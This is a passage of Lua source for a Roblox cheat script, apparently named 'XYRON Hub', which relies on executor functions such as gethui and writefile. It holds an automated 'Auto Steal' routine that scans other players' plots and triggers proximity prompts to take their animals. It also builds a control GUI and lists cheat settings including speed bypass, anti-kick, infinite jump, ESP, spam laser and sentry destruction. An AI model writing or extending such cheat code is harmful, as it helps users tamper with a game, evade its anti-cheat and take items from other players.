v3Bar(0)
	end
	function _G.AceV3AutoStealSync()
if V3.conn then
V3.enabled = true
return
end
V3.enabled=true; V3.progress=0; V3.currentUid=nil; V3.holding=false; V3.holdPrompt=nil; V3.cooldownUntil=0; V3.lastHoldPulse=0
-- VYNX: V3 dùng chung animal cache của Normal — ON scanner
pcall(function()
if _G.AceNormalSteal then
_G.AceNormalSteal.enabled = true
end
if _G.AceNormalAutoStealStart then
-- chỉ cần animals scan, không chạy doSteal Normal
end
end)
task.spawn(function()
while V3.enabled do
pcall(function()
local a = _G.AceNormalSteal
if not a then return end
a.animals = a.animals or {}
local plots = workspace:FindFirstChild("Plots")
if not plots then return end
local list = {}
for _, plot in ipairs(plots:GetChildren()) do
if plot:IsA("Model") then
local sign = plot:FindFirstChild("PlotSign")
local yb = sign and sign:FindFirstChild("YourBase")
local mine = yb and yb:IsA("BillboardGui") and yb.Enabled
if not mine then
local podiums = plot:FindFirstChild("AnimalPodiums")
if podiums then
for _, podium in ipairs(podiums:GetChildren()) do
if podium:IsA("Model") then
local base = podium:FindFirstChild("Base")
local spawn = base and base:FindFirstChild("Spawn")
if spawn then
table.insert(list, {
plot = plot.Name,
slot = podium.Name,
worldPosition = spawn.Position,
uid = plot.Name .. "_" .. podium.Name,
})
end
end
end
end
end
end
end
a.animals = list
end)
task.wait(2.5)
end
end)
V3.conn = RunService.Heartbeat:Connect(function(dt)
local mode = selectedStealMode
if mode == "V1" then mode = "Normal" end
if mode == "V2" then mode = "Semi" end
if not autoStealEnabled or mode ~= "V3" or not V3.enabled then
if V3.holdPrompt then v3Release(V3.holdPrompt) end
if V3.progress > 0 or V3.holding then
V3.progress=0; V3.currentUid=nil; V3.holding=false; V3.holdPrompt=nil; v3Bar(0)
end
return
end
if tick() < (V3.cooldownUntil or 0) then v3Bar(0); return end
local char = LP.Character
local hrp = char and (char:FindFirstChild("HumanoidRootPart") or char:FindFirstChild("UpperTorso"))
if not hrp then return end
local a = _G.AceNormalSteal
if a and (not a.animals or #a.animals == 0) and _G.AceNormalAutoStealStart then
-- ensure scanner has run
end
local target, bestDist = nil, math.huge
if a and a.animals then
for _, ad in ipairs(a.animals) do
local d = v3LiveDist(ad, hrp)
if d < bestDist then bestDist=d; target=ad end
end
end
local radius = tonumber(autoStealRadius) or (_G.AceNormalSteal and _G.AceNormalSteal.radius) or 60
if target and bestDist <= radius then
if V3.currentUid ~= target.uid then
if V3.holdPrompt then v3Release(V3.holdPrompt) end
V3.currentUid=target.uid; V3.progress=0; V3.holding=false; V3.holdPrompt=nil
end
local prompt = a and a.promptCache and a.promptCache[target.uid]
if (not prompt or not prompt.Parent) then
-- deep find like VYNX findPromptNormal
local plots = workspace:FindFirstChild("Plots")
local plot = plots and plots:FindFirstChild(target.plot)
local pods = plot and plot:FindFirstChild("AnimalPodiums")
local pod = pods and pods:FindFirstChild(target.slot)
local base = pod and pod:FindFirstChild("Base")
local spawn = base and base:FindFirstChild("Spawn")
if spawn then
local att = spawn:FindFirstChild("PromptAttachment")
if att then
for _, p in ipairs(att:GetChildren()) do
if p:IsA("ProximityPrompt") then prompt = p; break end
end
end
if not prompt then
for _, obj in ipairs(spawn:GetDescendants()) do
if obj:IsA("ProximityPrompt") then prompt = obj; break end
end
end
if prompt and a then a.promptCache[target.uid] = prompt end
end
end
local holdT = 1.4
local stopT = 0.35
if not prompt or not prompt.Parent then
V3.progress = math.clamp(V3.progress + (dt / holdT), 0, 1); v3Bar(V3.progress); return
end
V3.holdPrompt = prompt
local now = tick()
if (not V3.holding) or (now - (V3.lastHoldPulse or 0) > 0.1) then
V3.holding=true; V3.lastHoldPulse=now; v3Hold(prompt)
end
V3.progress = math.clamp(V3.progress + (dt / holdT), 0, 1)
v3Bar(V3.progress)
if V3.progress >= 1 then
v3Trigger(prompt)
-- 100% → 0 ngay, GIỮ target để đầy lại liền (không cần lại gần)
V3.progress = 0
V3.holding = false
V3.cooldownUntil = 0
v3Bar(0)
-- giữ currentUid + holdPrompt để frame sau tiếp tục hold
end
else
if V3.holding or V3.holdPrompt then v3Release(V3.holdPrompt); V3.holding=false; V3.holdPrompt=nil end
if V3.progress > 0 then
local stopT = 0.35
V3.progress = math.max(0, V3.progress - (dt / stopT)); v3Bar(V3.progress)
if V3.progress <= 0 then V3.currentUid=nil; v3Bar(0) end
end
end
end)
	end
end



-- ============================================================
-- AUTO STEAL GUI
-- ============================================================
task.spawn(function()
	local CONFIG_FILE = "XYRONHubAutoSteal"
	local BackgroundIDs = {"89504528485163","108697485255882","71211662493854","118953269416540","106345334781345","103042929344358","126137370200580","129236724255771","109053968018578","76085007631338","99416158073201","126860692354524","73226092831324","90280869222992","90746158236678","107977050874654","124475159163140","117085976067902","76582249427748","131388128481309","106050493494582","71852104184395","84453255265251","98541566010518","118963313877514","82757811555212","130451097419605","129030262345273","76292842640935","92910922537368","105960347086002","116720305084998","90341354549871","72399600208480","81834484116440","135088241492683","90453834580322","90631990302263","109619268613730","88369503310562","80708025126373","102253425322931","135181794444219","111941119745474","138739435956313","92966351305582","127008542588565","81233250155347","77446891363466","93417009946836","102729289645203","113953274092851","116355482429334","133090961209841","84995781107338"}

	local BASE_W, BASE_H, BASE_H_EXP = 300, 96, 240
	local saved = {
panelOpen = true, pos = nil, scale = 1.0, locked = false, expanded = false,
bgIndex = 1, radius = 60, enabled = false, mode = "V1",
	}
	pcall(function()
if isfile and isfile(CONFIG_FILE) and readfile then
local d = HttpService:JSONDecode(readfile(CONFIG_FILE))
if type(d) == "table" then
saved.panelOpen = d.panelOpen ~= false
saved.locked = d.locked == true
saved.expanded = d.expanded == true
saved.scale = math.clamp(tonumber(d.scale) or 1, 0.5, 2.5)
saved.bgIndex = math.clamp(tonumber(d.bgIndex) or 1, 1, #BackgroundIDs)
saved.radius = tonumber(d.radius) or 60
saved.enabled = d.enabled == true
saved.mode = (d.mode == "V2" or d.mode == "V3") and d.mode or "V1"
if type(d.pos) == "table" then saved.pos = d.pos end
end
end
	end)
	autoStealRadius = tonumber(saved.radius) or 60

	local main
	local function saveVAS()
pcall(function()
if not writefile or not main then return end
local p = main.Position
saved.pos = { xs = p.X.Scale, xo = p.X.Offset, ys = p.Y.Scale, yo = p.Y.Offset }
local uiMode = "V1"
if selectedStealMode == "Semi" or selectedStealMode == "V2" then
uiMode = (autoStealV2Version == "V2") and "V3" or "V2"
elseif selectedStealMode == "V3" then
uiMode = "V3"
end
writefile(CONFIG_FILE, HttpService:JSONEncode({
panelOpen = main.Visible,
locked = saved.locked,
expanded = saved.expanded,
scale = saved.scale,
pos = saved.pos,
bgIndex = saved.bgIndex,
radius = tonumber(autoStealRadius) or 60,
enabled = autoStealEnabled == true,
mode = uiMode,
}))
end)
	end

	local parent = (typeof(gethui) == "function" and gethui()) or game:GetService("CoreGui")
	pcall(function()
local o = parent:FindFirstChild("XYRONAutoStealGui"); if o then o:Destroy() end
local b = PlayerGui:FindFirstChild("XYRONAutoStealBarGui"); if b then b:Destroy() end
	end)

	local gui = Instance.new("ScreenGui")
	gui.Name = "XYRONAutoStealGui"
	gui.Enabled = false -- disabled: menu-only steal
	gui.ResetOnSpawn = false
	gui.IgnoreGuiInset = true
	gui.DisplayOrder = 50
	pcall(function() gui.Parent = parent end)
	if not gui.Parent then gui.Parent = PlayerGui end

	local function corner(o, r)
local c = Instance.new("UICorner"); c.CornerRadius = UDim.new(0, r or 10); c.Parent = o
	end
	local COL = {
bg = Color3.fromRGB(10, 10, 10), header = Color3.fromRGB(16, 16, 16), row = Color3.fromRGB(22, 22, 22),
stroke = Color3.fromRGB(51, 51, 51), white = Color3.fromRGB(240, 240, 240), dim = Color3.fromRGB(141, 141, 141),
green = Color3.fromRGB(181, 181, 181), greenBg = Color3.fromRGB(46, 46, 46), off = Color3.fromRGB(41, 41, 41),
bar = Color3.fromRGB(181, 181, 181), barBg = Color3.fromRGB(28, 28, 28),
	}

	main = Instance.new("Frame", gui)
	main.Size = UDim2.fromOffset(BASE_W, saved.expanded and BASE_H_EXP or BASE_H)
	main.BackgroundColor3 = COL.bg
	main.BorderSizePixel = 0
	main.Active = true
	main.Visible = saved.panelOpen ~= false
	main.ClipsDescendants = true
	main.ZIndex = 60
	corner(main, 12)
	Instance.new("UIStroke", main).Color = COL.stroke

	local bgImg = Instance.new("ImageLabel", main)
	bgImg.Size = UDim2.fromScale(1,1)
	bgImg.BackgroundTransparency = 1
	bgImg.ImageTransparency = 0.35
	bgImg.ScaleType = Enum.ScaleType.Crop
	bgImg.ZIndex = 60
	bgImg.Image = "rbxassetid://" .. BackgroundIDs[saved.bgIndex]
	pcall(function()
		local a = getRyxLogoAsset and getRyxLogoAsset()
		if a and a ~= "" then bgImg.Image = a end
	end)
	corner(bgImg, 12)

	local uiScale = Instance.new("UIScale", main)
	uiScale.Scale = saved.scale
	if type(saved.pos) == "table" then
main.Position = UDim2.new(tonumber(saved.pos.xs) or 0.5, tonumber(saved.pos.xo) or -140, tonumber(saved.pos.ys) or 0.12, tonumber(saved.pos.yo) or 0)
	else
main.Position = UDim2.new(0.5, -140, 0.12, 0)
	end

	local header = Instance.new("Frame", main)
	header.Size = UDim2.new(1,0,0,28)
	header.BackgroundColor3 = COL.header
	header.BackgroundTransparency = 0.25
	header.BorderSizePixel = 0
	header.ZIndex = 61
	corner(header, 12)

	local title = Instance.new("TextLabel", header)
	title.Size = UDim2.new(0, 72, 1, 0)
	title.Position = UDim2.fromOffset(8, 0)
	title.BackgroundTransparency = 1
	title.Text = "Auto Steal"
	title.TextColor3 = COL.white
	title.Font = Enum.Font.GothamBold
	title.TextSize = 11
	title.TextXAlignment = Enum.TextXAlignment.Left
	title.ZIndex = 62

	local modeBtns = {}
	for i, name in ipairs({"V1","V2","V3"}) do
local b = Instance.new("TextButton", header)
b.Size = UDim2.fromOffset(26, 20)
b.Position = UDim2.new(0, 78 + (i-1)*28, 0.5, -10)
b.BackgroundColor3 = COL.row
b.Text = name
b.TextColor3 = COL.white
b.Font = Enum.Font.GothamBold
b.TextSize = 10
b.ZIndex = 63
b.AutoButtonColor = false
corner(b, 6)
modeBtns[name] = b
	end

	local lockBtn = Instance.new("TextButton", header)
	lockBtn.Size = UDim2.fromOffset(22, 22)
	lockBtn.Position = UDim2.new(1, -92, 0.5, -11)
	lockBtn.BackgroundColor3 = Color3.fromRGB(28, 28, 28)
	lockBtn.Text = saved.locked and "🔒" or "🔓"
	lockBtn.TextSize = 11
	lockBtn.ZIndex = 63
	corner(lockBtn, 6)

	local onBtn = Instance.new("TextButton", header)
	onBtn.Size = UDim2.fromOffset(40, 20)
	onBtn.Position = UDim2.new(1, -66, 0.5, -10)
	onBtn.BackgroundColor3 = COL.off
	onBtn.Text = "OFF"
	onBtn.TextColor3 = COL.white
	onBtn.Font = Enum.Font.GothamBold
	onBtn.TextSize = 10
	onBtn.ZIndex = 63
	onBtn.AutoButtonColor = false
	corner(onBtn, 10)

	local expBtn = Instance.new("TextButton", header)
	expBtn.Size = UDim2.fromOffset(22, 22)
	expBtn.Position = UDim2.new(1, -24, 0.5, -11)
	expBtn.BackgroundColor3 = Color3.fromRGB(28, 28, 28)
	expBtn.Text = saved.expanded and "−" or "+"
	expBtn.TextColor3 = COL.white
	expBtn.Font = Enum.Font.GothamBold
	expBtn.TextSize = 14
	expBtn.ZIndex = 63
	corner(expBtn, 6)

	local body = Instance.new("Frame", main)
	body.Size = UDim2.new(1, -16, 0, 44)
	body.Position = UDim2.fromOffset(8, 30)
	body.BackgroundTransparency = 1
	body.ZIndex = 61

	-- % steal bar — to, rõ, đẹp
	local statusLbl = Instance.new("TextLabel", body)
	statusLbl.Name = "Percent"
	statusLbl.Size = UDim2.new(0.55, 0, 0, 22)
	statusLbl.Position = UDim2.fromOffset(0, 0)
	statusLbl.BackgroundTransparency = 1
	statusLbl.Text = "0%"
	statusLbl.TextColor3 = Color3.fromRGB(255, 255, 255)
	statusLbl.TextStrokeColor3 = Color3.fromRGB(0, 0, 0)
	statusLbl.TextStrokeTransparency = 0.2
	statusLbl.Font = Enum.Font.GothamBlack
	statusLbl.TextSize = 20
	statusLbl.TextXAlignment = Enum.TextXAlignment.Left
	statusLbl.ZIndex = 64

	local radiusLbl = Instance.new("TextLabel", body)
	radiusLbl.Size = UDim2.new(0.45, 0, 0, 16)
	radiusLbl.Position = UDim2.new(0.55, 0, 0, 3)
	radiusLbl.BackgroundTransparency = 1
	radiusLbl.Text = "Radius: 60"
	radiusLbl.TextColor3 = COL.dim
	radiusLbl.Font = Enum.Font.GothamBold
	radiusLbl.TextSize = 11
	radiusLbl.TextXAlignment = Enum.TextXAlignment.Right
	radiusLbl.ZIndex = 62

	local barBg = Instance.new("Frame", body)
	barBg.Size = UDim2.new(1, 0, 0, 14)
	barBg.Position = UDim2.fromOffset(0, 26)
	barBg.BackgroundColor3 = COL.barBg
	barBg.BorderSizePixel = 0
	barBg.ZIndex = 62
	corner(barBg, 6)
	local barFill = Instance.new("Frame", barBg)
	barFill.Size = UDim2.new(0, 0, 1, 0)
	barFill.BackgroundColor3 = Color3.fromRGB(215, 215, 215)
	barFill.BorderSizePixel = 0
	barFill.ZIndex = 63
	corner(barFill, 6)
	local barGrad = Instance.new("UIGradient", barFill)
	barGrad.Color = ColorSequence.new({
ColorSequenceKeypoint.new(0, Color3.fromRGB(184, 184, 184)),
ColorSequenceKeypoint.new(1, Color3.fromRGB(236, 236, 236)),
	})

	local expandPanel = Instance.new("Frame", main)
	expandPanel.Size = UDim2.new(1, -16, 0, 130)
	expandPanel.Position = UDim2.fromOffset(8, 78)
	expandPanel.BackgroundTransparency = 1
	expandPanel.ZIndex = 61
	expandPanel.Visible = saved.expanded == true

	local radTitle = Instance.new("TextLabel", expandPanel)
	radTitle.Size = UDim2.new(1,0,0,14)
	radTitle.BackgroundTransparency = 1
	radTitle.Text = "Radius (studs)"
	radTitle.TextColor3 = COL.white
	radTitle.Font = Enum.Font.GothamBold
	radTitle.TextSize = 10
	radTitle.TextXAlignment = Enum.TextXAlignment.Left
	radTitle.ZIndex = 62

	local radBox = Instance.new("TextBox", expandPanel)
	radBox.Size = UDim2.new(0, 70, 0, 24)
	radBox.Position = UDim2.fromOffset(0, 18)
	radBox.BackgroundColor3 = COL.row
	radBox.BorderSizePixel = 0
	radBox.Text = tostring(math.floor(autoStealRadius))
	radBox.TextColor3 = COL.white
	radBox.Font = Enum.Font.GothamBold
	radBox.TextSize = 12
	radBox.ClearTextOnFocus = false
	radBox.ZIndex = 63
	corner(radBox, 6)

	local radMinus = Instance.new("TextButton", expandPanel)
	radMinus.Size = UDim2.fromOffset(28, 24)
	radMinus.Position = UDim2.fromOffset(78, 18)
	radMinus.BackgroundColor3 = COL.row
	radMinus.Text = "−"
	radMinus.TextColor3 = COL.white
	radMinus.Font = Enum.Font.GothamBold
	radMinus.TextSize = 14
	radMinus.ZIndex = 63
	corner(radMinus, 6)

	local radPlus = Instance.new("TextButton", expandPanel)
	radPlus.Size = UDim2.fromOffset(28, 24)
	radPlus.Position = UDim2.fromOffset(110, 18)
	radPlus.BackgroundColor3 = COL.row
	radPlus.Text = "+"
	radPlus.TextColor3 = COL.white
	radPlus.Font = Enum.Font.GothamBold
	radPlus.TextSize = 14
	radPlus.ZIndex = 63
	corner(radPlus, 6)

	local bgTitle = Instance.new("TextLabel", expandPanel)
	bgTitle.Size = UDim2.new(1,0,0,14)
	bgTitle.Position = UDim2.fromOffset(0, 48)
	bgTitle.BackgroundTransparency = 1
	bgTitle.Text = "Background #1/" .. tostring(#BackgroundIDs)
	bgTitle.TextColor3 = COL.white
	bgTitle.Font = Enum.Font.GothamBold
	bgTitle.TextSize = 10
	bgTitle.TextXAlignment = Enum.TextXAlignment.Left
	bgTitle.ZIndex = 62

	local bgPrev = Instance.new("TextButton", expandPanel)
	bgPrev.Size = UDim2.fromOffset(40, 24)
	bgPrev.Position = UDim2.fromOffset(0, 66)
	bgPrev.BackgroundColor3 = COL.row
	bgPrev.Text = "◀"
	bgPrev.TextColor3 = COL.white
	bgPrev.Font = Enum.Font.GothamBold
	bgPrev.TextSize = 12
	bgPrev.ZIndex = 63
	corner(bgPrev, 6)

	local bgNext = Instance.new("TextButton", expandPanel)
	bgNext.Size = UDim2.fromOffset(40, 24)
	bgNext.Position = UDim2.fromOffset(46, 66)
	bgNext.BackgroundColor3 = COL.row
	bgNext.Text = "▶"
	bgNext.TextColor3 = COL.white
	bgNext.Font = Enum.Font.GothamBold
	bgNext.TextSize = 12
	bgNext.ZIndex = 63
	corner(bgNext, 6)

	local scaleTitle = Instance.new("TextLabel", expandPanel)
	scaleTitle.Size = UDim2.new(0, 80, 0, 14)
	scaleTitle.Position = UDim2.fromOffset(100, 50)
	scaleTitle.BackgroundTransparency = 1
	scaleTitle.Text = "Size GUI"
	scaleTitle.TextColor3 = COL.dim
	scaleTitle.Font = Enum.Font.GothamBold
	scaleTitle.TextSize = 10
	scaleTitle.TextXAlignment = Enum.TextXAlignment.Left
	scaleTitle.ZIndex = 62

	local scaleMinus = Instance.new("TextButton", expandPanel)
	scaleMinus.Size = UDim2.fromOffset(36, 24)
	scaleMinus.Position = UDim2.fromOffset(100, 66)
	scaleMinus.BackgroundColor3 = COL.row
	scaleMinus.Text = "−"
	scaleMinus.TextColor3 = COL.white
	scaleMinus.Font = Enum.Font.GothamBold
	scaleMinus.TextSize = 16
	scaleMinus.ZIndex = 63
	corner(scaleMinus, 6)

	local scalePlus = Instance.new("TextButton", expandPanel)
	scalePlus.Size = UDim2.fromOffset(36, 24)
	scalePlus.Position = UDim2.fromOffset(142, 66)
	scalePlus.BackgroundColor3 = COL.row
	scalePlus.Text = "+"
	scalePlus.TextColor3 = COL.white
	scalePlus.Font = Enum.Font.GothamBold
	scalePlus.TextSize = 16
	scalePlus.ZIndex = 63
	corner(scalePlus, 6)

	local scaleVal = Instance.new("TextLabel", expandPanel)
	scaleVal.Size = UDim2.fromOffset(48, 24)
	scaleVal.Position = UDim2.fromOffset(184, 66)
	scaleVal.BackgroundTransparency = 1
	scaleVal.Text = string.format("%.0f%%", (saved.scale or 1) * 100)
	scaleVal.TextColor3 = COL.white
	scaleVal.Font = Enum.Font.GothamBold
	scaleVal.TextSize = 12
	scaleVal.ZIndex = 62

	local function applyBg(idx)
saved.bgIndex = math.clamp(tonumber(idx) or 1, 1, #BackgroundIDs)
bgImg.Image = "rbxassetid://" .. BackgroundIDs[saved.bgIndex]
-- Default / first slot prefers RYX logo
if saved.bgIndex == 1 then
 pcall(function()
  local a = getRyxLogoAsset and getRyxLogoAsset()
  if a and a ~= "" then bgImg.Image = a end
 end)
end
bgTitle.Text = "Background #" .. saved.bgIndex .. "/" .. #BackgroundIDs
saveVAS()
	end

	local function setRadius(v)
v = math.clamp(math.floor(tonumber(v) or 60), 1, 500)
autoStealRadius = v
_G.AceStealRadii = _G.AceStealRadii or {}
if selectedStealMode == "Normal" or selectedStealMode == "V1" then
_G.AceStealRadii.Normal = v
elseif selectedStealMode == "V3" then
_G.AceStealRadii.V3 = v
else
_G.AceStealRadii.Semi = v
end
if _G.AceNormalAutoStealSetRadius then pcall(_G.AceNormalAutoStealSetRadius, v) end
if _G.AceSemiSteal then _G.AceSemiSteal.radius = v end
radBox.Text = tostring(v)
radiusLbl.Text = "Radius: " .. tostring(v)
saveVAS()
	end

	local function currentMode()
if selectedStealMode == "Semi" then
return (autoStealV2Version == "V2") and "V3" or "V2"
end
if selectedStealMode == "V3" then return "V3" end
return "V1"
	end

	local function applyMode(mode)
_G.AceStealRadii = _G.AceStealRadii or { Normal = 60, Semi = 9, V3 = 60 }
if mode == "V1" then
selectedStealMode = "Normal"
autoStealRadius = _G.AceStealRadii.Normal or 60
elseif mode == "V2" then
selectedStealMode = "Semi"
autoStealV2Version = "V1"
autoStealRadius = _G.AceStealRadii.Semi or 9
else
selectedStealMode = "Semi"
autoStealV2Version = "V2"
autoStealRadius = _G.AceStealRadii.Semi or _G.AceStealRadii.V3 or 9
end
setRadius(autoStealRadius)
if autoStealEnabled and _G.AceAutoStealSync then
pcall(_G.AceAutoStealSync)
end
saveVAS()
	end

	local function styleModes()
local cur = currentMode()
for n,b in pairs(modeBtns) do
local on = (n == cur)
b.BackgroundColor3 = on and Color3.fromRGB(240, 240, 240) or COL.row
b.TextColor3 = on and Color3.fromRGB(10, 10, 10) or COL.white
end
	end

	local function refreshUI()
local on = autoStealEnabled == true
onBtn.Text = on and "ON" or "OFF"
onBtn.BackgroundColor3 = on and COL.greenBg or COL.off
onBtn.TextColor3 = on and COL.green or COL.white
radiusLbl.Text = "Radius: " .. tostring(math.floor(tonumber(autoStealRadius) or 60))
styleModes()
	end

	local function setStealOn(state)
autoStealEnabled = state and true or false
_G.autoStealEnabled = autoStealEnabled
-- ensure setups exist
pcall(function()
if _G.__AceSetupNormalAutoSteal then _G.__AceSetupNormalAutoSteal() end
end)
pcall(function()
if _G.__AceSetupSemiAutoSteal then _G.__AceSetupSemiAutoSteal() end
end)
if _G.AceAutoStealSync then
local ok, err = pcall(_G.AceAutoStealSync)
if not ok then warn("[AutoSteal] Sync error:", err) end
else
warn("[AutoSteal] AceAutoStealSync missing")
end
-- force start if still not
if autoStealEnabled then
local mode = selectedStealMode
if mode == "Normal" or mode == "V1" then
if _G.AceNormalAutoStealStart then pcall(_G.AceNormalAutoStealStart) end
elseif mode == "Semi" or mode == "V2" or mode == "V3" then
-- V3 UI = Semi Version2
if mode == "V3" then
selectedStealMode = "Semi"
autoStealV2Version = "V2"
end
if _G.AceSemiAutoStealStart then pcall(_G.AceSemiAutoStealStart) end
end
end
refreshUI()
saveVAS()
print("[AutoSteal] ON=", autoStealEnabled, "mode=", selectedStealMode, "radius=", autoStealRadius)
	end

	onBtn.MouseButton1Click:Connect(function() setStealOn(not autoStealEnabled) end)
	for name,b in pairs(modeBtns) do
b.MouseButton1Click:Connect(function() applyMode(name); refreshUI() end)
	end
	expBtn.MouseButton1Click:Connect(function()
saved.expanded = not saved.expanded
expandPanel.Visible = saved.expanded
main.Size = UDim2.fromOffset(BASE_W, saved.expanded and BASE_H_EXP or BASE_H)
expBtn.Text = saved.expanded and "−" or "+"
saveVAS()
	end)
	lockBtn.MouseButton1Click:Connect(function()
saved.locked = not saved.locked
lockBtn.Text = saved.locked and "🔒" or "🔓"
saveVAS()
	end)
	radBox.FocusLost:Connect(function() setRadius(radBox.Text) end)
	radMinus.MouseButton1Click:Connect(function() setRadius((tonumber(autoStealRadius) or 60) - 1) end)
	radPlus.MouseButton1Click:Connect(function() setRadius((tonumber(autoStealRadius) or 60) + 1) end)
	bgPrev.MouseButton1Click:Connect(function() applyBg(saved.bgIndex - 1) end)
	bgNext.MouseButton1Click:Connect(function() applyBg(saved.bgIndex + 1) end)
	scaleMinus.MouseButton1Click:Connect(function()
saved.scale = math.clamp((saved.scale or 1) - 0.1, 0.5, 2.5)
uiScale.Scale = saved.scale
scaleVal.Text = string.format("%.0f%%", saved.scale * 100)
saveVAS()
	end)
	scalePlus.MouseButton1Click:Connect(function()
saved.scale = math.clamp((saved.scale or 1) + 0.1, 0.5, 2.5)
uiScale.Scale = saved.scale
scaleVal.Text = string.format("%.0f%%", saved.scale * 100)
saveVAS()
	end)

	RunService.RenderStepped:Connect(function()
local p = math.clamp(tonumber(_G.AceStealBarProgress) or 0, 0, 1)
barFill.Size = UDim2.new(p, 0, 1, 0)
radiusLbl.Text = "Radius: " .. tostring(math.floor(tonumber(autoStealRadius) or 60))
local pct = math.floor(p * 100 + 0.5)
if p > 0.005 then
statusLbl.Text = string.format("%d%%", pct)
statusLbl.TextSize = 22
statusLbl.Font = Enum.Font.GothamBlack
if pct >= 100 then
statusLbl.TextColor3 = Color3.fromRGB(219, 219, 219)
elseif pct >= 75 then
statusLbl.TextColor3 = Color3.fromRGB(226, 226, 226)
else
statusLbl.TextColor3 = Color3.fromRGB(255, 255, 255)
end
statusLbl.TextStrokeTransparency = 0.15
else
statusLbl.Text = autoStealEnabled and "READY" or "IDLE"
statusLbl.TextSize = 16
statusLbl.Font = Enum.Font.GothamBold
statusLbl.TextColor3 = autoStealEnabled and Color3.fromRGB(225, 225, 225) or COL.dim
statusLbl.TextStrokeTransparency = 0.35
end
	end)

	do
local dragging, start, startPos = false, nil, nil
local function begin(input)
if saved.locked then return end
if input.UserInputType == Enum.UserInputType.MouseButton1 or input.UserInputType == Enum.UserInputType.Touch then
dragging = true; start = input.Position; startPos = main.Position
end
end
header.InputBegan:Connect(begin)
main.InputBegan:Connect(begin)
UserInputService.InputChanged:Connect(function(input)
if not dragging or saved.locked then return end
if input.UserInputType == Enum.UserInputType.MouseMovement or input.UserInputType == Enum.UserInputType.Touch then
local d = input.Position - start
main.Position = UDim2.new(startPos.X.Scale, startPos.X.Offset + d.X, startPos.Y.Scale, startPos.Y.Offset + d.Y)
end
end)
UserInputService.InputEnded:Connect(function(input)
if input.UserInputType == Enum.UserInputType.MouseButton1 or input.UserInputType == Enum.UserInputType.Touch then
if dragging then dragging = false; saveVAS() end
end
end)
	end

	-- Restore mode + ON/OFF đã lưu
	pcall(function()
if saved.mode == "V2" then
selectedStealMode = "Semi"
autoStealV2Version = "V1"
elseif saved.mode == "V3" then
selectedStealMode = "Semi"
autoStealV2Version = "V2"
else
selectedStealMode = "Normal"
end
setRadius(autoStealRadius)
	end)
	refreshUI()
	applyBg(saved.bgIndex)
	if saved.enabled then
task.defer(function()
pcall(function() setStealOn(true) end)
end)
	end
	print("[AutoSteal] GUI ready — mode=", saved.mode, "enabled=", saved.enabled, "scale=", saved.scale)
end)
]==])
	end
end)

local St = {
	antiGummy = true, antiRagdoll = false, antiPaint = true, antiBoogie = true,
	toolAim = true, speedOn = true, infJump = true, bodyLock = false, bodyLockRange = 20,
	activeMode = "Normal",
	modes = {
Normal = { norm = 59, steal = 30, key = Enum.KeyCode.T },
Lagger = { norm = 18, steal = 24, key = Enum.KeyCode.Q },
Custom = { norm = 33, steal = 33, key = Enum.KeyCode.C },
	},
	dropMode = 2, -- 1 Stand/Fling, 2 Jump
	instaMode = "V1",
	mobileBtns = true, guiLock = false, -- default ON: Drop / Insta / TP buttons
	showStealBtn = true, showLaggerPanel = false, showPingLaggerPanel = false, showSpeedBypassPanel = false, speedBypassLock = false, panelGuiScale = 0.7, panelGuiWidth = 1, laggerPanelLock = false, pingPanelLock = false, -- hiện nút Auto Steal ngoài (độc lập auto steal on/off)
	btnShape = "Square", -- Round | Box | Square
	btnScale = 0.75,
	menuScale = 1.0,
	btnSizes = { mode = 50, drop = 50, insta = 50, tp = 50, sentry = 50, steal = 50 },
	keys = {
Drop = Enum.KeyCode.X,
TPDown = Enum.KeyCode.F,
InstaReset = Enum.KeyCode.Z,
DestroySentry = Enum.KeyCode.H,
AutoSteal = nil, -- nil = None (no key)
	},
	esp = false, tracer = false, antiLag = false,
	antiKick = true, wallOpacity = 0.12, speedMethod = "Velocity",
	destroySentry = false,
	spamLaser = false, spamPaint = false,
	counterLaser = false, counterBoogie = false, counterSwapBody = false,
	equipOnDrop = false,
}
local ToggleRefs = {} -- để Reset All cập nhật UI

local CFG = "XYRONAllgear.json"
local _saveToken = 0
function autoSaveDebounced()
	_saveToken = _saveToken + 1
	local t = _saveToken
	task.delay(0.35, function()
if t == _saveToken then pcall(saveCfg) end
	end)
end
function _serializeValue(v, depth)
	depth = depth or 0
	if depth > 6 then return nil end
	local t = typeof(v)
	if t == "number" or t == "string" or t == "boolean" then
return v
	elseif t == "EnumItem" then
return v.Name
	elseif t == "table" then
local out = {}
for k2, v2 in pairs(v) do
local kt = type(k2)
if kt == "string" or kt == "number" then
local sv = _serializeValue(v2, depth + 1)
if sv ~= nil then out[k2] = sv end
end
end
return out
	end
	return nil
end
function saveCfg()
	local d = {}
	-- dump TOÀN BỘ St (mọi key có thể JSON được)
	for k, v in pairs(St) do
if type(k) == "string" then
-- không lưu base/pet TP — chỉ nhớ vị trí panel
if k == "_saveBase" or k == "_savePet" or k == "saveBase" or k == "savePet"
or k == "_delayBase" or k == "_delayPet" then
-- skip
elseif k == "modes" or k == "keys" then
-- skip, handle below
else
local sv = _serializeValue(v)
if sv ~= nil then d[k] = sv end
end
end
	end
	d.modes = {}
	for k, m in pairs(St.modes or {}) do
if type(m) == "table" then
d.modes[k] = {
norm = tonumber(m.norm) or 16,
steal = tonumber(m.steal) or 16,
key = (typeof(m.key) == "EnumItem" and m.key.Name) or (type(m.key) == "string" and m.key) or "Unknown",
}
end
	end
	d.keys = {}
	for k, v in pairs(St.keys or {}) do
d.keys[k] = (typeof(v) == "EnumItem" and v.Name) or tostring(v)
	end
	local ok, err = pcall(function()
if not writefile then error("no writefile") end
d._saveBase = nil
	d._savePet = nil
	d.saveBase = nil
	d.savePet = nil
	d._delayBase = nil
	d._delayPet = nil
	writefile(CFG, HttpService:JSONEncode(d))
	end)
	if not ok then
warn("[XYRON] saveCfg fail:", err)
	end
	return ok
end
function loadCfg()
	local ok, data = pcall(function()
if isfile and readfile then
if isfile(CFG) then
return HttpService:JSONDecode(readfile(CFG))
end
for _, old in ipairs({"RaraOnflop.json", "XYRONHub_FullMenu_v1.json", "XYRONHub_Config.json", "XYRON.json"}) do
if isfile(old) then
local d = HttpService:JSONDecode(readfile(old))
pcall(function() writefile(CFG, HttpService:JSONEncode(d)) end)
return d
end
end
end
	end)
	if not (ok and type(data) == "table") then return false end
	for k, v in pairs(data) do
if type(k) == "string" and k ~= "modes" and k ~= "keys" then
St[k] = v
end
	end
	if type(data.modes) == "table" then
for k, m in pairs(data.modes) do
if type(m) == "table" then
St.modes[k] = St.modes[k] or { norm = 59, steal = 30, key = Enum.KeyCode.Unknown }
St.modes[k].norm = tonumber(m.norm) or St.modes[k].norm
